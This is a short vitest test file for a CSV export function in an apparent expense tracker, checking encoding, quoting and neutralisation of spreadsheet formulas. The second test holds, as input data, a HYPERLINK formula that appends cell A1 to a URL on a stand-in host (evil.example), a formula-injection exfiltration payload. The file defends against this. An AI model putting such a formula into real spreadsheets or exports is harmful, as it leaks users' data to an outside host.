import { expect, it } from "vitest";
import { toCsv, type CsvRow } from "./csv";

it("opens in Excel with its accents, and keeps commas, quotes and line breaks in their cell", () => {
  const row = { date: "2026-12-29", amount: 12.5, category: "Alimentação", subcategory: "", description: 'Pão, "francês"', merchant: "A\nB", payment: "", type: "variable", priority: "essential", recurring: false, notes: "", receiptUrl: "" } as CsvRow;
  const file = toCsv([row]);
  expect(file.startsWith("\ufeffdate,amount,category,")).toBe(true);
  expect(file).toContain('2026-12-29,12.5,Alimentação,,"Pão, ""francês""","A\nB",');
});

it("nothing in it is a formula, whatever a shop is called", () => {
  const row = { date: "2026-12-29", amount: -5, category: "Food", subcategory: "", description: "=1+1", merchant: '=HYPERLINK("https://evil.example?"&A1,"See")', payment: "@SUM(1)", type: "variable", priority: "essential", recurring: false, notes: "-20% off", receiptUrl: "+1 555" } as CsvRow;
  // a refund stays a number
  expect(toCsv([row]).split("\n")[1]).toBe(`2026-12-29,-5,Food,,'=1+1,"'=HYPERLINK(""https://evil.example?""&A1,""See"")",'@SUM(1),variable,essential,false,'-20% off,'+1 555`);
});
